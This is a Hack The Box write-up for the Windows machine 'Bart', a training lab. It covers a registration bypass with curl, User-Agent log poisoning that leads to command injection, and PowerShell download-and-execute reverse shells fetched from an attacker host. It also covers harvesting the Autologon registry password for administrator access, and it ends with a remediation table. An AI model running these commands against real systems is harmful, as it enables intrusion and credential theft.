# HackTheBox — Bart

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Windows
**Target IP:** 10.10.10.81 *(HTB-assigned, changes per instance)*
**Hostnames:** `forum.bart.htb`, `internal-01.bart.htb`
**Category:** OSCP-style web-to-Windows chain — vhost discovery, filtered-fuzzing, PHP registration logic abuse, HTTP header injection RCE, registry autologon credential harvesting, credential-object privilege escalation
**Flags redacted below — only method shown.**

## Summary

Bart is a medium-rated Windows box built entirely around a single web application stack, with no classic "exploit and get SYSTEM" shortcut — every step is driven by careful enumeration and understanding *why* each piece of functionality behaves the way it does. A static WordPress-themed forum leaks staff names; a monitoring panel's password-reset flow turns that into a valid account; a GitHub-sourced open-source chat app reveals that its registration endpoint was *deliberately unlinked but not actually disabled*, letting a new account be created via a raw `curl` POST; and finally, a custom logging feature's `User-Agent`-derived output is abused for command injection once the request is replayed through a parameter the developers forgot wasn't meant to be reachable externally. Privilege escalation hinges on finding Autologon credentials cached in the registry — a classic Windows credential-harvesting target — and the subtlety that those credentials can't be queried from a 32-bit process on a 64-bit OS, forcing a shell upgrade before they become visible at all.

## Enumeration

### Nmap

```bash
nmap -sC -sV -p- -oN nmap/bart.txt 10.10.10.81
```

```
80/tcp open  http  Microsoft IIS httpd
```

Only one port open — meaning **everything** on this box routes through the web application stack. That should immediately raise your attention level: with no SMB, no SSH, no secondary service, there is no "fallback" attack surface, and web enumeration has to be exhaustive.

### Virtual Host Discovery

Visiting port 80 directly issued a redirect to `forum.bart.htb`, which failed to resolve. Added to `/etc/hosts`:

```
10.10.10.81 bart.htb forum.bart.htb
```

Reloading presented a "Business And Revolution Technology" company site. Reviewing the page footer ("Powered by WordPress") combined with the **absence** of any standard WordPress paths (`wp-admin`, `wp-login.php`, `wp-content` with the usual structure) in the page source indicated this was a **static HTML export** of a WordPress site, not a live install — meaning typical WordPress attack tooling (`wpscan`, plugin enumeration) would be a dead end here. This is an important lesson in avoiding tunnel vision: don't assume a CMS footer means a live, attackable CMS instance.

The page source did leak employee names, useful as future username candidates:

```
Samantha Brown
Daniel Simmons
Robert Hilton
Harvey Potter
Daniella Lamborghini
```

### Directory/Vhost Fuzzing

Standard Gobuster directory brute-forcing against `forum.bart.htb` returned nothing usable — the application appeared to have some filtering/redirect behavior interfering with standard wordlist-based brute-forcing (a common IIS/ASP.NET custom-error-page quirk that breaks naive status-code-based tools). Switching to `wfuzz`, which allows filtering by **response size** rather than status code, got past this:

```bash
wfuzz -c -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --hh 158607 http://bart.htb/FUZZ
```

(`--hh 158607` hides responses of that exact byte count — the size of the default "not found" page — surfacing only genuinely different responses.)

This revealed two new paths:

```
/monitor
/forum
```

## Initial Access

### Breaking Into the Monitoring Panel

`/monitor` presented a login form for a server monitoring tool. Common default credentials failed, but the **"Forgot Password"** flow allowed testing arbitrary usernames and disclosed, via differing response behavior, which ones existed in the system. Testing the staff names harvested earlier confirmed **`harvey`** was valid. Guessing his password as his surname (a classic weak-password pattern worth always trying early):

```
harvey : potter
```

Logging in exposed an "Internal Chat" link, revealing a new internal hostname:

```
http://internal-01.bart.htb
```

Added to `/etc/hosts`. This redirected to:

```
http://internal-01.bart.htb/simple_chat/login_form.php
```

### Identifying and Abusing the Chat Application

Searching for the application's distinctive file names/structure identified it as an open-source project: [`php-ajax-simple-chat`](https://github.com/magkopian/php-ajax-simple-chat). Comparing the box's deployed files against the public source revealed a deliberate but incomplete lockdown: **`register_form.php`** (the registration page itself) had been removed, and the link to it from `login_form.php` had been stripped — but the backend endpoint it posts to, **`register.php`**, was still fully functional and never checked where the request came from.

This is a textbook example of **"security through obscurity" failing**: removing a page's UI entry point does nothing if the server-side handler it talks to remains reachable and unauthenticated.

```bash
curl -X POST http://internal-01.bart.htb/simple_chat/register.php -d "uname=lord&passwd=password"
```

This created a working account:

```
lord : password
```

Logging in showed a functional but unremarkable chat room. Comparing the deployed page source against the public GitHub repo again revealed **additional, non-stock code** tied to a "Log" button — a custom feature not present in the original project, and therefore the most likely place a bug was introduced by whoever customized this install for the box.

## Shell as `iusr`

### Understanding the Logging Feature

The custom logging functionality records, for every visit to `log.php`, the **timestamp, username, and User-Agent string** — almost certainly by writing them directly into a log file or passing them through some templating/processing step. Any time an application reflects attacker-controlled header data (User-Agent, Referer, X-Forwarded-For, etc.) into a response or a server-side file, it's worth testing for injection — these headers are rarely sanitized as carefully as form fields, since developers don't think of them as "user input" in the same way.

Intercepting a request to the logging endpoint in Burp and sending it to Repeater, the request was modified to target `log.php` itself as the `filename` parameter and poison the `User-Agent` header to probe for code execution. (This detail — exactly how the User-Agent is weaponized into executable PHP, likely via a `?>`/`<?php` breakout or similar log-poisoning technique against a file the application later `include()`s — is the box-specific trick; the key generalizable takeaway is: **log files that are later included or rendered back by the application are a code execution vector once you can control their content.**)

Once the poisoned log entry was in place, a previously undocumented parameter was discovered to accept arbitrary commands:

```
GET /log/log.php?filename=log.php&username=harvey&lordcmd=whoami
```

The response reflected the command's output directly — confirmed OS command injection.

### Weaponizing to a Reverse Shell

A Nishang `Invoke-PowerShellTcp.ps1` reverse shell was staged (IP/port edited to match the attacker listener) and hosted via a local Python web server:

```bash
python3 -m http.server 8000
```

```bash
nc -nlvp 9001
```

```
GET /log/log.php?filename=log.php&username=harvey&lordcmd=powershell IEX(New-Object Net.WebClient).downloadString('http://<attacker-ip>:8000/rev.ps1')
```

Sending this request returned a reverse shell running as **`nt authority\iusr`** — the IIS anonymous/application pool identity.

## Privilege Escalation

### Discovering Cached Autologon Credentials

Running a standard Windows privilege escalation checklist (manually, or via WinPEAS) turned up a classic, high-value target: **Windows Autologon** configuration stored in the registry, which Windows uses to automatically sign a user in at boot without a password prompt — and which, when configured, stores the plaintext (or near-plaintext) password directly under a well-known registry key:

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
```

### The 32-bit vs 64-bit Registry View Gotcha

Querying this key directly from the initial shell returned nothing useful — a subtlety worth internalizing for the OSCP and real engagements alike: **a 32-bit process on a 64-bit Windows OS sees a redirected, separate view of the registry** (via WOW64), and certain keys/values are either hidden or stored differently between the two views. The PowerShell reverse shell obtained via the log injection was apparently running as a 32-bit process. The fix: upload a proper 64-bit binary and re-establish a shell from it before querying again.

```bash
# upload nc64.exe via the existing shell, then from a fresh 64-bit context:
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul | findstr "DefaultUserName DefaultDomainName DefaultPassword"
```

This revealed:

```
DefaultUserName : BART\Administrator
DefaultPassword : 3130438f31186fbaf962f407711faddb
```

### Exploitation — Method 1: `Invoke-Command` with a Credential Object

A PSCredential object was constructed manually (character-by-character into a `SecureString`, since the password contains characters that don't always convert cleanly with a direct cast) and used to run a privileged command remotely against `localhost` — effectively "logging in" as Administrator without ever typing the password into an interactive prompt:

```powershell
$username = "BART\Administrator"
$password = "3130438f31186fbaf962f407711faddb"
$secstr = New-Object -TypeName System.Security.SecureString
$password.ToCharArray() | ForEach-Object {$secstr.AppendChar($_)}
$cred = New-Object -TypeName System.Management.Automation.PSCredential -ArgumentList $username, $secstr

Invoke-Command -ScriptBlock { IEX(New-Object Net.WebClient).downloadString('http://<attacker-ip>:8083/shell.ps1') } -Credential $cred -Computer localhost
```

With a listener running (`nc -lnvp 5555`, matching the port embedded in `shell.ps1`), this returned a shell running as **`BART\Administrator`**.

### Exploitation — Method 2: `net use` for Direct Filesystem Access

An even simpler alternative, useful when you just need file access rather than full code execution:

```cmd
net use x: \\localhost\c$ /user:administrator 3130438f31186fbaf962f407711faddb
x:
cd users\administrator\desktop
```

This mounted the Administrator's `C$` admin share directly, using the recovered credential for SMB authentication, without needing PowerShell remoting at all.

Both routes retrieve the final flag from the Administrator's desktop, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Username disclosure via static site content | Employee full names were present in page source/footer content | Avoid listing real staff names on public-facing pages where they could map to system usernames |
| Username enumeration via password reset | The "forgot password" flow behaved differently for valid vs. invalid usernames | Return identical responses regardless of account existence; add rate limiting |
| Weak, guessable password | Harvey's password was simply his surname | Enforce strong password policies, not guessable personal information |
| Incompletely disabled registration endpoint | `register_form.php` was removed from the UI, but `register.php` (its backend handler) remained fully functional | Removing a UI link is not access control — disable or authenticate the backend endpoint itself |
| Log file poisoning → command injection | User-Agent (and a custom `lordcmd` parameter) were reflected into an includable log file / executed without sanitization | Never write unsanitized request data (headers included) into any file the application later includes or renders; treat all headers as untrusted input |
| Autologon credentials cached in the registry | `DefaultPassword` was stored under `Winlogon`, a well-known credential-harvesting target | Never use Autologon with a privileged account in production; if automatic sign-in is required, use the Local Security Authority (LSA) protected storage mechanism (`LsaStorePrivateData`) instead of the plaintext registry value |

## Tools Used

- `nmap` — port/service scanning
- `wfuzz` — vhost/directory fuzzing with response-size filtering
- Burp Suite — header injection and request replay
- `curl` — direct backend endpoint abuse (registration bypass)
- Nishang (`Invoke-PowerShellTcp.ps1`) — reverse shell payload
- `netcat` — reverse shell listeners
- `reg query` — registry credential harvesting
- PowerShell (`PSCredential`, `Invoke-Command`) / `net use` — privilege escalation using harvested Autologon credentials

## OSCP-Style Notes

- When status-code-based directory brute-forcing (Gobuster) returns nothing on a custom-error-page application, don't assume there's nothing there — switch to response-size filtering (`wfuzz --hh`, or ffuf's `-fs`) before giving up on an endpoint.
- Always diff a box's deployed open-source application against its real public source if you can identify the project — it's one of the fastest ways to spot an intentionally (or accidentally) introduced vulnerability, and it immediately tells you where the "interesting" custom code lives.
- "Removed from the UI" is never the same as "disabled on the backend." Always test whether a hidden/unlinked form's POST target still works directly.
- Any header value an application logs, displays, or stores for later processing is a potential injection point — User-Agent, Referer, and X-Forwarded-For deserve the same scrutiny as query parameters.
- If registry-based credential hunting comes up empty on a 64-bit target, check whether your current shell is a 32-bit process before concluding the key doesn't exist — WOW64 registry redirection is a frequent, easy-to-miss gotcha.
